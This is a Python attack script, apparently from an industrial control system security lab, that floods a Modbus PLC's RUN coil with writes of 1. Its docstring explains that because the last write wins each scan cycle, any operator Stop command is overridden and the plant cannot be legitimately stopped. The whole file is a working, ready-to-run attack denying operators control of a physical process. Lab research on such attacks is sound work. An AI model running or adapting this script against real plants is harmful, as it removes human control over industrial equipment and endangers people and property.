#!/usr/bin/env python
"""Replaces the original attacks/never_stop.py.

The original faked CONTACT/LEVEL to keep the plant "running" regardless
of sensor state. That doesn't work here (LEVEL/CONTACT are genuine,
non-writable Discrete Inputs — see ARCHITECTURE.md §9). The actual
equivalent doesn't need sensor spoofing at all: just flood RUN=1.

Since the Soft-PLC's scan cycle re-reads RUN every ~100ms
(ARCHITECTURE.md §6.1) and whichever write landed most recently wins,
flooding RUN=1 faster than an operator can click Stop means any
legitimate Stop command gets overridden within one scan. Effect: denial
of operator control, not denial of service — the plant can't be
legitimately stopped while this runs.
"""

import argparse

from common import RUN, UNIT_ID, connect


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=502)
    args = parser.parse_args()

    client = connect(args.host, args.port)
    print(f"Flooding RUN=1 on {args.host}:{args.port} (Ctrl+C to stop)...")
    try:
        while True:
            client.write_coil(RUN, True, slave=UNIT_ID)
    except KeyboardInterrupt:
        pass
    finally:
        client.close()


if __name__ == "__main__":
    main()
